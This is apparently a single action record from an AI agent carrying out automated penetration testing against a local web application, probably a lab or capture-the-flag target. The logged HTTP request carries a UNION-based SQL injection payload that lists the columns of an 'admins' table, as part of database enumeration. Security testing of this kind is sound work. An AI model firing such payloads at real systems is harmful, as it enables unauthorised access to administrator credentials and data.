# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 查询admins表字段名以确定正确列数与字段结构

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 期望响应中回显admins表的列名列表","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='admins'-- -","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"查询admins表字段名以确定正确列数与字段结构","identifier":"sqli_enum_admins_columns","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

